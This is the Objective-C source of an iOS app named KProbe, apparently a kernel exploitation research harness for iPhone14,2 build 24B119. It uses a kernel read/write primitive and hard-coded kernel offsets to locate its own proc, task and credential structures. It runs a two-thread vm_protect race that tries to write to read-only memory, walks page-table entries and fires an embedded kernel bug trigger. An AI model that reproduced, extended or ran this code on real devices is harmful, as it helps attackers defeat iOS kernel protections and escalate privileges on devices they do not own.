#import <UIKit/UIKit.h>
#import <Foundation/Foundation.h>
#import <mach/mach.h>
#import <mach/vm_region.h>
#import <mach-o/loader.h>
#import <sys/utsname.h>
#import <sys/sysctl.h>
#import <pthread.h>
#import <signal.h>
#import <setjmp.h>
#import <unistd.h>
#import <spawn.h>
#import <sys/wait.h>
#import <fcntl.h>
#import <sys/mman.h>
#import <stdlib.h>
#import <errno.h>
#import "krw/krw.h"
#import "krw/target_profile.h"
#import "taskwalk.h"
#import "trigger_embedded.h"

// 1 = init -> info -> kread32(kernelBase) -> deinit only.
// 0 = also run the ids/map dump and the SPTM race test.
#define KP_MINIMAL 1

// 1 = run the read-only, throttled task sampler right after the KRW sanity read.
#define KP_TASKWALK 1

// iOS 16.5 SDK cannot include <mach/mach_vm.h> (it #errors), same as F1OOB-PoC/main.m.
extern kern_return_t mach_vm_allocate(vm_map_t target, mach_vm_address_t *address,
                                      mach_vm_size_t size, int flags);
extern kern_return_t mach_vm_deallocate(vm_map_t target, mach_vm_address_t address,
                                        mach_vm_size_t size);
extern kern_return_t mach_vm_protect(vm_map_t target_task, mach_vm_address_t address,
                                     mach_vm_size_t size, boolean_t set_maximum,
                                     vm_prot_t new_protection);
extern kern_return_t mach_vm_write(vm_map_t target_task, mach_vm_address_t address,
                                   vm_offset_t data, mach_msg_type_number_t dataCnt);
extern kern_return_t mach_vm_region(vm_map_t target_task, mach_vm_address_t *address,
                                    mach_vm_size_t *size, vm_region_flavor_t flavor,
                                    vm_region_info_t info,
                                    mach_msg_type_number_t *infoCnt,
                                    mach_port_t *object_name);

static NSMutableString *gLog;
static NSString *gLogPath;

static void L(NSString *fmt, ...) {
    va_list ap; va_start(ap, fmt);
    NSString *s = [[NSString alloc] initWithFormat:fmt arguments:ap];
    va_end(ap);
    [gLog appendString:s]; [gLog appendString:@"\n"];
    [gLog writeToFile:gLogPath atomically:YES encoding:NSUTF8StringEncoding error:nil];
    NSLog(@"[KP] %@", s);
}

static uint64_t kread64(uint64_t addr) {
    uint64_t v = 0;
    int st = krw_kreadbuf(addr, &v, 8);
    if (st != KRWStatusOK)
        L(@"[KP] kread64(0x%llx) failed st=%d err=%@", addr, st, krw_last_error());
    return v;
}
static uint32_t kread32(uint64_t addr) {
    uint32_t v = 0;
    int st = krw_kreadbuf(addr, &v, 4);
    if (st != KRWStatusOK)
        L(@"[KP] kread32(0x%llx) failed st=%d err=%@", addr, st, krw_last_error());
    return v;
}

// ---------------- iPhone14,2 24B119 (kernelcache sha256 eca347bf...5561) ----------------
// task->map = 0x28 (ptrauth-signed pointer; 0x3c8 is task_proc_ro)
// proc->p_proc_ro = 0x18 ; proc_ro->pr_task = 0x08 ; proc_ro->p_ucred = 0x30
// proc->p_pid = 0x60
#define KP_TASK_MAP_OFF       0x28ULL
#define KP_TASK_PROC_RO_OFF   0x3c8ULL
#define KP_PROC_PROC_RO_OFF   0x18ULL
#define KP_PROC_RO_TASK_OFF   0x08ULL
#define KP_PROC_RO_UCRED_OFF  0x30ULL
#define KP_PROC_PID_OFF       0x60ULL
#define KP_SOCKET_PID_HASH_DESCRIPTOR 0xfffffff00adf42d8ULL

#define KP_MAP_HDR_LINKS_OFF  0x00ULL
#define KP_VME_NEXT_OFF       0x08ULL
#define KP_VME_START_OFF      0x10ULL
#define KP_VME_END_OFF        0x18ULL
#define KP_VME_OBJECT_OFF     0x28ULL

static BOOL kp_is_kptr(uint64_t v) { return v >= 0xfffffff000000000ULL; }

static uint32_t kp_pid_hash(uint32_t pid) {
    pid ^= pid >> 16;
    pid *= 0x7feb352dU;
    pid ^= pid >> 15;
    pid *= 0x846ca68bU;
    pid ^= pid >> 16;
    return pid;
}

// __DATA (0xfffffff00ad28000..0xfffffff00adc0000) is the live writable kernel
// data segment: 0xa397b70 (inside 0xa3979e0) does ADRP 0xfffffff00ad4c000 and
// increments [cpu_base+0x1278] on every SPTM leaf-table call.  The earlier
// panic address 0xfffffff00ad20000 was __KLDDATA, the *preceding* segment that
// is unmapped at runtime; __DATA itself is mapped.
#define KP_DATA_PERCPU_BASE    0xfffffff00ad4c000ULL
#define KP_SPTM_COUNTER_OFF    0x1278ULL

static uint64_t kp_tte_r(uint64_t addr, const char *label) {
    uint64_t v = 0;
    int st = krw_kreadbuf(addr, &v, sizeof(v));
    if (st != KRWStatusOK) {
        L(@"[TTE] FAIL %s @0x%016llx st=%d", label, (unsigned long long)addr, st);
        return 0;
    }
    return v;
}

// arm64e kernel pointers keep their low 48 bits and use 0xffff in bits[63:48];
// strip any PAC in the top 16 bits without executing privileged PAUTH insns.
static uint64_t kp_strip_kpac(uint64_t v) {
    return (v & 0x0000ffffffffffffULL) | 0xffff000000000000ULL;
}

typedef struct {
    uint64_t proc;
    uint64_t proc_ro;
    uint64_t task;
} kp_ids_t;

static kp_ids_t ktask_from_pid(uint64_t slide) {
    kp_ids_t ids = {0, 0, 0};
    uint64_t desc = kread64(KP_SOCKET_PID_HASH_DESCRIPTOR + slide);
    if (!desc) return ids;
    unsigned shift = (unsigned)((desc >> 48) & 0xff);
    if (shift < 32 || shift > 63) { L(@"[KP] pid-hash shift invalid %u", shift); return ids; }
    uint64_t mask = UINT64_MAX >> shift;
    uint64_t hashTable = desc | 0x00ff000000000000ULL;
    uint64_t index = kp_pid_hash((uint32_t)getpid()) & mask;
    if (mask < 7 || mask > UINT32_MAX || (mask & (mask + 1)) != 0 || index + 5 > mask) {
        L(@"[KP] pid hash geometry invalid mask=0x%llx index=0x%llx", mask, index);
        return ids;
    }
    uint64_t link = kread64(hashTable + index * 8);
    uint64_t proc = 0;
    for (unsigned depth = 0; depth < 16 && link; depth++) {
        uint64_t pidWord = 0;
        if (krw_kreadbuf(link - 0x40, &pidWord, 4) != KRWStatusOK) break;
        if ((uint32_t)pidWord == (uint32_t)getpid()) { proc = link - 0xa0; break; }
        uint64_t next = 0;
        if (krw_kreadbuf(link, &next, 8) != KRWStatusOK) break;
        link = next;
    }
    if (!proc) { L(@"[KP] pid %d absent from its hash bucket", getpid()); return ids; }
    ids.proc = proc;
    ids.proc_ro = kread64(proc + KP_PROC_PROC_RO_OFF);
    ids.task = kread64(ids.proc_ro + KP_PROC_RO_TASK_OFF);
    L(@"[KP] pid=%d proc=0x%llx proc_ro=0x%llx task=0x%llx", getpid(), proc, ids.proc_ro, ids.task);
    return ids;
}

// ---- (1) validate re-derived offsets on the live proc/task/ucred objects ----
static void kp_validate_ids(kp_ids_t ids) {
    if (!ids.proc || !ids.proc_ro || !ids.task) {
        L(@"[KP] validate: ids incomplete");
        return;
    }
    uint32_t pid = kread32(ids.proc + KP_PROC_PID_OFF);
    L(@"[KP] validate: proc+0x%llx p_pid=%u expect=%d -> %s",
      (unsigned long long)KP_PROC_PID_OFF, pid, getpid(),
      pid == (uint32_t)getpid() ? @"OK" : @"MISMATCH");

    uint64_t backref = kread64(ids.task + KP_TASK_PROC_RO_OFF);
    L(@"[KP] validate: task+0x3c8 (task_proc_ro)=0x%llx proc_ro=0x%llx -> %s",
      backref, ids.proc_ro, backref == ids.proc_ro ? @"OK" : @"MISMATCH");

    L(@"[KP] validate: task=0x%llx in-kernel-range=%s", ids.task,
      kp_is_kptr(ids.task) ? @"YES" : @"NO");

    uint64_t ucred = kread64(ids.proc_ro + KP_PROC_RO_UCRED_OFF);
    L(@"[KP] validate: proc_ro+0x30 p_ucred=0x%llx", ucred);
    if (kp_is_kptr(ucred)) {
        for (int i = 0; i < 0x40; i += 8)
            L(@"[KP]   ucred+0x%02x = 0x%016llx", i, (unsigned long long)kread64(ucred + i));
        L(@"[KP]   ucred+0x18 w32=0x%x (candidate cr_uid)", kread32(ucred + 0x18));
        L(@"[KP]   ucred+0x1c w32=0x%x (candidate cr_gid)", kread32(ucred + 0x1c));
    }
}

// ---- (2) SPTM race reproducibility (asuka4scape: two-thread vm_protect race) ----
#define KP_PAGE 0x4000ULL
#define KP_RACE_ATTEMPTS 4000

typedef struct {
    uint64_t page;
    volatile int running;
    int core;
} kp_race_ctx_t;

static void kp_pin_core(int core) {
    thread_affinity_policy_data_t policy = { core + 1 };
    thread_policy_set(mach_thread_self(), THREAD_AFFINITY_POLICY,
                      (thread_policy_t)&policy, 1);
}
static void *kp_race_ro_thread(void *arg) {
    kp_race_ctx_t *c = (kp_race_ctx_t *)arg;
    kp_pin_core(c->core);
    while (c->running) {
        mach_vm_protect(mach_task_self(), c->page, KP_PAGE, false, VM_PROT_READ);
    }
    return NULL;
}
static void *kp_race_rw_thread(void *arg) {
    kp_race_ctx_t *c = (kp_race_ctx_t *)arg;
    kp_pin_core(c->core);
    while (c->running) {
        mach_vm_protect(mach_task_self(), c->page, KP_PAGE, false,
                        VM_PROT_READ | VM_PROT_WRITE);
    }
    return NULL;
}

static sigjmp_buf g_kp_jmp;
static volatile int g_kp_jmp_active = 0;
static void kp_sig_handler(int sig) {
    if (g_kp_jmp_active) { siglongjmp(g_kp_jmp, 1); }
}

static void kp_sptm_race_test(void) {
    L(@"[KP] ---- SPTM race test (vm_protect RO/RW, 2 threads, %d attempts) ----", KP_RACE_ATTEMPTS);
    mach_vm_address_t page = 0;
    if (mach_vm_allocate(mach_task_self(), &page, KP_PAGE, VM_FLAGS_ANYWHERE) != KERN_SUCCESS) {
        L(@"[KP] race: alloc failed");
        return;
    }
    mach_vm_protect(mach_task_self(), page, KP_PAGE, true, VM_PROT_READ | VM_PROT_WRITE);
    memset((void *)page, 0, KP_PAGE);
    mach_vm_protect(mach_task_self(), page, KP_PAGE, false, VM_PROT_READ);

    struct sigaction sa;
    memset(&sa, 0, sizeof(sa));
    sa.sa_handler = kp_sig_handler;
    sigemptyset(&sa.sa_mask);
    sigaction(SIGBUS, &sa, NULL);
    sigaction(SIGSEGV, &sa, NULL);

    kp_race_ctx_t a = { page, 1, 0 }, b = { page, 1, 1 };
    pthread_t ta, tb;
    pthread_create(&ta, NULL, kp_race_ro_thread, &a);
    pthread_create(&tb, NULL, kp_race_rw_thread, &b);

    int successes = 0, raceSuccess = 0, faults = 0, roTries = 0, skipped = 0;
    uint32_t val = 0xDEADBEEF;
    for (int i = 0; i < KP_RACE_ATTEMPTS; i++) {
        mach_vm_address_t qa = page; mach_vm_size_t qsz = 0;
        vm_region_basic_info_data_64_t info;
        mach_msg_type_number_t cnt = VM_REGION_BASIC_INFO_COUNT_64;
        mach_port_t obj = MACH_PORT_NULL;
        if (mach_vm_region(mach_task_self(), &qa, &qsz, VM_REGION_BASIC_INFO_64,
                           (vm_region_info_t)&info, &cnt, &obj) != KERN_SUCCESS) break;
        if (obj) mach_port_deallocate(mach_task_self(), obj);
        if (info.protection & VM_PROT_WRITE) { skipped++; continue; }
        roTries++;
        if (sigsetjmp(g_kp_jmp, 1) == 0) {
            g_kp_jmp_active = 1;
            kern_return_t kr = mach_vm_write(mach_task_self(), page, (pointer_t)&val, 4);
            g_kp_jmp_active = 0;
            if (kr == KERN_SUCCESS) {
                successes++;
                mach_vm_address_t qa2 = page; mach_vm_size_t qsz2 = 0;
                vm_region_basic_info_data_64_t info2;
                mach_msg_type_number_t cnt2 = VM_REGION_BASIC_INFO_COUNT_64;
                mach_port_t obj2 = MACH_PORT_NULL;
                if (mach_vm_region(mach_task_self(), &qa2, &qsz2, VM_REGION_BASIC_INFO_64,
                                   (vm_region_info_t)&info2, &cnt2, &obj2) == KERN_SUCCESS) {
                    if (obj2) mach_port_deallocate(mach_task_self(), obj2);
                    if (!(info2.protection & VM_PROT_WRITE)) raceSuccess++;
                }
            }
        } else {
            faults++;
        }
    }
    a.running = 0; b.running = 0;
    pthread_join(ta, NULL); pthread_join(tb, NULL);
    mach_vm_protect(mach_task_self(), page, KP_PAGE, true, VM_PROT_READ | VM_PROT_WRITE);
    mach_vm_deallocate(mach_task_self(), page, KP_PAGE);
    L(@"[KP] race: roTries=%d vm_write_successes=%d race_confirmed=%d faults=%d skipped_writable=%d",
      roTries, successes, raceSuccess, faults, skipped);
    L(@"[KP] race: %s", raceSuccess > 0 ? @"SPTM race CONFIRMED (RO before+after)" : @"SPTM race NOT confirmed");
}

static void kprobe_run(void) {
    L(@"=== KProbe start ===");
    struct utsname un;
    uname(&un);
    char build[64] = {0};
    size_t len = sizeof(build);
    if (sysctlbyname("kern.osversion", build, &len, NULL, 0) != 0) build[0] = 0;
    const KRWTargetProfile *p = KRWTargetProfileFind(@(un.machine), @(build));
    L(@"[KP] machine=%s build=%s profile=%@", un.machine, build,
      p ? KRWTargetProfileName(p) : @"<none>");
    if (p) {
        L(@"[KP] profile subtype=%u read=%s write=%s exact=%s zero=%s",
          p->hwxCPUSubtype, p->readTemplate, p->writeTemplate,
          p->exactWriteTemplate, p->zeroTemplate);
        L(@"[KP] profile staticBase=0x%llx textExec=0x%llx caps=0x%llx",
          (unsigned long long)p->staticKernelBase,
          (unsigned long long)p->textExecBase,
          (unsigned long long)p->capabilities);
    }

    krw_log_block_t logger = ^(NSString *line) { L(@"[KRW] %@", line); };
    if (krw_init(logger) != KRWStatusOK) {
        L(@"[KP] krw_init failed: %@", krw_last_error());
        L(@"=== KProbe aborted ===");
        return;
    }
    KRWInfo info = krw_info();
    L(@"[KP] base=0x%llx slide=0x%llx", info.kernelBase, info.kernelSlide);

    uint32_t magic = 0;
    int rc = krw_kreadbuf(info.kernelBase, &magic, sizeof(magic));
    L(@"[KP] kread32(kernelBase) rc=%d magic=0x%08x expect=0x%08x -> %@",
      rc, magic, (uint32_t)MH_MAGIC_64,
      (rc == KRWStatusOK && magic == (uint32_t)MH_MAGIC_64) ? @"OK" : @"MISMATCH");

#if KP_TASKWALK
    L(@"[KP] ---- read-only task walk probe ----");
    int twr = tw_run(info.kernelSlide, ^(NSString *line) { L(@"[TW] %@", line); });
    L(@"[KP] task walk probe rc=%d", twr);
#endif

#if !KP_MINIMAL
    kp_ids_t ids = ktask_from_pid(info.kernelSlide);
    kp_validate_ids(ids);

    if (ids.task) {
        uint64_t map = kread64(ids.task + KP_TASK_MAP_OFF);
        L(@"[KP] task=0x%llx map=0x%llx", ids.task, map);
        if (kp_is_kptr(map)) {
            L(@"[KP] map header dump:");
            for (int i = 0; i < 0x40; i += 8)
                L(@"[KP]   map+0x%02x = 0x%016llx", i,
                  (unsigned long long)kread64(map + i));
        }
    } else {
        L(@"[KP] task_t not resolved");
        L(@"[KP] sanity read kernelBase: 0x%016llx",
          (unsigned long long)kread64(info.kernelBase));
    }

    kp_sptm_race_test();
#else
    L(@"[KP] minimal path: ids/map/race skipped");
#endif

    int d = krw_deinit();
    L(@"[KP] deinit rc=%d %@", d, krw_last_error());
    L(@"=== KProbe done ===");
}

// Read-only resolution of the current process's pmap -> leaf table -> TTE
// array, following the exact field offsets used by 0xa3979e0.  Every target
// address is either inside the mapped __DATA segment or derived from a
// verified kernel pointer; we never dereference an unchecked address.
static void kp_tte_probe(uint64_t slide) {
    L(@"[TTE] === begin slide=0x%016llx ===", (unsigned long long)slide);

    uint64_t caddr = KP_DATA_PERCPU_BASE + slide + KP_SPTM_COUNTER_OFF;
    uint64_t c1 = kp_tte_r(caddr, "sptm_counter_1");
    if (!c1) { L(@"[TTE] abort: __DATA per-CPU counter unreadable"); return; }
    usleep(100000);
    uint64_t c2 = kp_tte_r(caddr, "sptm_counter_2");
    L(@"[TTE] DATA percpu @0x%016llx c1=%llu c2=%llu delta=%lld",
      (unsigned long long)caddr, (unsigned long long)c1,
      (unsigned long long)c2, (long long)(c2 - c1));

    kp_ids_t ids = ktask_from_pid(slide);
    if (!ids.task) { L(@"[TTE] abort: task not resolved"); return; }

    uint64_t map_raw = kp_tte_r(ids.task + KP_TASK_MAP_OFF, "task->map");
    if (!kp_is_kptr(map_raw)) { L(@"[TTE] abort: task->map invalid"); return; }
    uint64_t vm_map = kp_strip_kpac(map_raw);
    L(@"[TTE] task->map raw=0x%016llx stripped=0x%016llx", map_raw, vm_map);

    // vm_map_protect 0xa308d1c: x11=[map+0x28]; x17=(x11&~3)+0x58;
    // pmap = autda([x17], x17|0x250c<<48).
    uint64_t map28 = kp_tte_r(vm_map + 0x28, "map+0x28");
    uint64_t tagbase = kp_is_kptr(map28) ? (map28 & ~3ULL) : kp_strip_kpac(map28);
    if (!kp_is_kptr(tagbase)) { L(@"[TTE] abort: map+0x28 invalid"); return; }
    uint64_t pmap_raw = kp_tte_r(tagbase + 0x58, "pmap_raw");
    uint64_t pmap = kp_strip_kpac(pmap_raw);
    if (!kp_is_kptr(pmap)) { L(@"[TTE] abort: pmap invalid"); return; }
    L(@"[TTE] pmap raw=0x%016llx stripped=0x%016llx", pmap_raw, pmap);

    uint64_t root = kp_tte_r(pmap + 0x00, "pmap+0x00");
    uint64_t lo   = kp_tte_r(pmap + 0x10, "pmap+0x10");
    uint64_t hi   = kp_tte_r(pmap + 0x18, "pmap+0x18");
    uint64_t tbl  = kp_tte_r(pmap + 0x20, "pmap+0x20");
    L(@"[TTE] pmap root=0x%016llx lo=0x%016llx hi=0x%016llx tbl=0x%016llx",
      root, lo, hi, tbl);
    if (!kp_is_kptr(root) || !kp_is_kptr(tbl) || lo >= hi) {
        L(@"[TTE] abort: pmap geometry invalid"); return;
    }

    uint64_t d0     = kp_tte_r(tbl + 0x00, "tbl+0x00");
    uint64_t d10    = kp_tte_r(tbl + 0x10, "tbl+0x10");
    uint64_t d18    = kp_tte_r(tbl + 0x18, "tbl+0x18");
    uint64_t w25    = kp_tte_r(tbl + 0x40, "tbl+0x40") & 0xffffffffULL;
    uint64_t w23    = (kp_tte_r(tbl + 0x48, "tbl+0x48") & 0xffffffffULL);
    uint64_t sh     = kp_tte_r(tbl + 0x58, "tbl+0x58");
    uint64_t vmask  = kp_tte_r(tbl + 0x70, "tbl+0x70");
    if (!d0 || w25 > 2 || w23 < 1 || w23 > 8) {
        L(@"[TTE] abort: tbl geometry invalid"); return;
    }
    uint64_t dptr = d0 + (w23 - 1) * 0x38ULL;
    uint64_t dptr10 = kp_tte_r(dptr + 0x10, "desc+0x10");
    uint64_t dptr18 = kp_tte_r(dptr + 0x18, "desc+0x18");
    uint64_t idxptr = d0 + ((w25 << 6) - (w25 << 3));
    uint64_t idx10  = kp_tte_r(idxptr + 0x10, "idx+0x10");
    uint64_t idx18  = kp_tte_r(idxptr + 0x18, "idx+0x18");
    L(@"[TTE] tbl d0=0x%016llx d10=0x%016llx d18=0x%016llx w25=%llu w23=%llu sh=%llu vmask=0x%016llx",
      d0, d10, d18, w25, w23, sh, vmask);
    L(@"[TTE] desc dptr=0x%016llx +10=0x%016llx +18=0x%016llx idxptr=0x%016llx +10=0x%016llx +18=0x%016llx",
      dptr, dptr10, dptr18, idxptr, idx10, idx18);

    // Allocate the same 1MiB-aligned region used by the embedded trigger and
    // compute the leaf-table TTE slot exactly as 0xa397a78..0xa397a88 does.
    void *raw = mmap(NULL, 0x200000, PROT_READ | PROT_WRITE,
                     MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (raw == MAP_FAILED) { L(@"[TTE] abort: mmap failed"); return; }
    uintptr_t va = ((uintptr_t)raw + 0xfffffULL) & ~0xfffffULL;
    uint64_t index = ((va & vmask) & idx18) >> (idx10 & 63);
    uint64_t tte_addr = root + (index & 0xffffffffULL) * 8ULL;
    munmap(raw, 0x200000);
    L(@"[TTE] region=0x%016llx index=%llu tte_array=0x%016llx",
      (unsigned long long)va, (unsigned long long)index, tte_addr);

    unsigned b0 = 0, b1 = 0;
    for (int i = 0; i < 8; i++) {
        uint64_t t = kp_tte_r(tte_addr + (uint64_t)i * 8ULL, "tte");
        if (!t) break;
        unsigned bit2 = (unsigned)((t >> 2) & 1ULL);
        bit2 ? b1++ : b0++;
        L(@"[TTE] tte[%d]=0x%016llx type=%llu bit2=%u",
          i, (unsigned long long)t, (unsigned long long)(t & 7ULL), bit2);
    }
    L(@"[TTE] snapshot bit2_0=%u bit2_1=%u mixed=%@",
      b0, b1, (b0 && b1) ? @"YES" : @"NO");
    L(@"[TTE] === end ===");
}

@interface AppDelegate : UIResponder <UIApplicationDelegate>
@property (nonatomic, strong) UIWindow *window;
@property (nonatomic, strong) UITextView *tv;
- (void)runEmbeddedTrigger:(NSString *)name;
- (void)runTTEProbe;
@end

@implementation AppDelegate
- (BOOL)application:(UIApplication *)app didFinishLaunchingWithOptions:(NSDictionary *)opts {
    gLog = [NSMutableString new];
    NSString *docs = [NSHomeDirectory() stringByAppendingPathComponent:@"Documents"];
    NSString *dir = [docs stringByAppendingPathComponent:@"KProbe"];
    [[NSFileManager defaultManager] createDirectoryAtPath:dir
                              withIntermediateDirectories:YES attributes:nil error:nil];
    gLogPath = [dir stringByAppendingPathComponent:@"latest.log"];
    [gLog writeToFile:gLogPath atomically:YES encoding:NSUTF8StringEncoding error:nil];

    self.window = [[UIWindow alloc] initWithFrame:[UIScreen mainScreen].bounds];
    UIViewController *vc = [UIViewController new];
    self.tv = [[UITextView alloc] initWithFrame:vc.view.bounds];
    self.tv.editable = NO;
    self.tv.selectable = YES;
    self.tv.autoresizingMask = UIViewAutoresizingFlexibleWidth |
                               UIViewAutoresizingFlexibleHeight;
    self.tv.font = [UIFont monospacedSystemFontOfSize:10 weight:UIFontWeightRegular];
    [vc.view addSubview:self.tv];
    // Sideloaded/signed installs cannot expose the app container to Filza.
    // A Copy Log button exports the full transcript through the pasteboard,
    // and every L() line is also emitted via NSLog for USB device consoles.
    vc.navigationItem.rightBarButtonItem =
        [[UIBarButtonItem alloc] initWithTitle:@"Copy Log"
                                         style:UIBarButtonItemStylePlain
                                        target:self
                                        action:@selector(copyLog)];
    UIBarButtonItem *triggerItem =
        [[UIBarButtonItem alloc] initWithTitle:@"Trigger"
                                         style:UIBarButtonItemStylePlain
                                        target:self
                                        action:@selector(runTrigger)];
    UIBarButtonItem *baselineItem =
        [[UIBarButtonItem alloc] initWithTitle:@"Baseline"
                                         style:UIBarButtonItemStylePlain
                                        target:self
                                        action:@selector(runBaseline)];
    UIBarButtonItem *tteItem =
        [[UIBarButtonItem alloc] initWithTitle:@"TTE"
                                         style:UIBarButtonItemStylePlain
                                        target:self
                                        action:@selector(runTTEProbe)];
    vc.navigationItem.leftBarButtonItems = @[triggerItem, baselineItem, tteItem];
    UINavigationController *nav =
        [[UINavigationController alloc] initWithRootViewController:vc];
    self.window.rootViewController = nav;
    [self.window makeKeyAndVisible];

    // Live tail: mirror the on-disk log into the text view while kprobe_run()
    // is still executing.  L() rewrites gLogPath atomically on every line, so
    // the main thread can read the file instead of sharing gLog across threads.
    __weak AppDelegate *weakSelf = self;
    [NSTimer scheduledTimerWithTimeInterval:0.5 repeats:YES block:^(NSTimer *timer) {
        AppDelegate *strongSelf = weakSelf;
        if (!strongSelf) { [timer invalidate]; return; }
        NSString *text = [NSString stringWithContentsOfFile:gLogPath
                                                   encoding:NSUTF8StringEncoding
                                                      error:nil];
        if (text.length == 0 || [text isEqualToString:strongSelf.tv.text]) return;
        strongSelf.tv.text = text;
        [strongSelf.tv scrollRangeToVisible:NSMakeRange(text.length - 1, 1)];
    }];

    dispatch_after(dispatch_time(DISPATCH_TIME_NOW, (int64_t)(0.5 * NSEC_PER_SEC)),
                   dispatch_get_main_queue(), ^{
        dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
            @autoreleasepool { kprobe_run(); }
            dispatch_async(dispatch_get_main_queue(), ^{
                self.tv.text = [gLog copy];
                if (self.tv.text.length > 0)
                    [self.tv scrollRangeToVisible:NSMakeRange(self.tv.text.length - 1, 1)];
            });
        });
    });
    return YES;
}

- (void)runTrigger {
    [self runEmbeddedTrigger:@"trigger_v2"];
}

- (void)runBaseline {
    [self runEmbeddedTrigger:@"trigger_v2_baseline"];
}

- (void)runTTEProbe {
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        @autoreleasepool {
            static atomic_int tte_running = 0;
            if (atomic_exchange(&tte_running, 1)) {
                L(@"[TTE] already running");
                return;
            }
            krw_log_block_t logger = ^(NSString *line) { L(@"[KRW] %@", line); };
            if (krw_init(logger) != KRWStatusOK) {
                L(@"[TTE] krw_init failed: %@", krw_last_error());
                atomic_store(&tte_running, 0);
                return;
            }
            KRWInfo info = krw_info();
            kp_tte_probe(info.kernelSlide);
            krw_deinit();
            atomic_store(&tte_running, 0);
        }
    });
}

static atomic_int kp_trig_running = 0;

static void kp_trig_objc_log(const char *line, void *ctx) {
    (void)ctx;
    L(@"[TRIG] %s", line);
}

- (void)runEmbeddedTrigger:(NSString *)name {
    int baseline = [name isEqualToString:@"trigger_v2_baseline"];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
        @autoreleasepool {
            if (atomic_exchange(&kp_trig_running, 1)) {
                L(@"[TRIG] already running; ignoring %@", name);
                return;
            }
            NSString *dir = [NSHomeDirectory() stringByAppendingPathComponent:@"Documents/KProbe"];
            NSString *cfg = [dir stringByAppendingPathComponent:@"trigger.cfg"];
            long iters = 200000;
            NSString *cfgText = [NSString stringWithContentsOfFile:cfg
                                                         encoding:NSUTF8StringEncoding
                                                            error:nil];
            for (NSString *raw in [cfgText componentsSeparatedByCharactersInSet:
                                   [NSCharacterSet newlineCharacterSet]]) {
                NSString *line = [raw stringByTrimmingCharactersInSet:
                                  [NSCharacterSet whitespaceCharacterSet]];
                if ([line hasPrefix:@"iters="]) {
                    long v = strtol([line substringFromIndex:6].UTF8String, NULL, 10);
                    if (v > 0) iters = v;
                }
            }
            L(@"[TRIG] start %@ iters=%ld (in-process)",
              baseline ? @"baseline" : @"concurrent", iters);
            int rc = kp_trigger_run(iters, baseline, kp_trig_objc_log, NULL);
            L(@"[TRIG] %@ finished rc=%d", name, rc);
            atomic_store(&kp_trig_running, 0);
        }
    });
}

- (void)copyLog {
    NSString *text = [NSString stringWithContentsOfFile:gLogPath
                                               encoding:NSUTF8StringEncoding
                                                  error:nil] ?: [gLog copy] ?: @"";
    [UIPasteboard generalPasteboard].string = text;
    UIAlertController *alert = [UIAlertController
        alertControllerWithTitle:@"Log Copied"
                         message:[NSString stringWithFormat:@"%lu bytes on clipboard",
                                  (unsigned long)text.length]
                  preferredStyle:UIAlertControllerStyleAlert];
    [alert addAction:[UIAlertAction actionWithTitle:@"OK"
                                           style:UIAlertActionStyleDefault
                                         handler:nil]];
    [self.window.rootViewController presentViewController:alert
                                                 animated:YES
                                               completion:nil];
}
@end

int main(int argc, char **argv) {
    @autoreleasepool {
        return UIApplicationMain(argc, argv, nil, NSStringFromClass([AppDelegate class]));
    }
}
